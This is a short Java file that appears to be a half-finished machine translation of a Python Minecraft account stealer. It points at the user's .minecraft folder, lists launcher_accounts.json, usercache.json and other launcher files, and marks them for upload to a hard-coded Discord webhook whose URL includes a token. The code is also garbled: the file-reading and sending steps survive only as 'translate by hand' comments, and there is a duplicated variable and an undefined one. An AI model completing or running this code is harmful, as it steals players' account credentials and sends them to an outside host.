public class Main {
    public static void main(String[] args) {
        String x = "";
        // TODO: translate by hand: webhook = DiscordWebhook(url='https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt')
        // setup paths
        // TODO: translate by hand: apd = os.getenv('APPDATA')
        String mc = apd + "\\.minecraft\\";
        // add webhook files
        ArrayList<String> files = new ArrayList<>(List.of("launcher_accounts.json", "usercache.json", "launcher_profiles.json", "launcher_log.txt"));
        for (String x : files) {
            // TODO: translate by hand: with open(mc + x, "rb") as f:
        }
        // TODO: translate by hand: response = webhook.execute()
    }
}
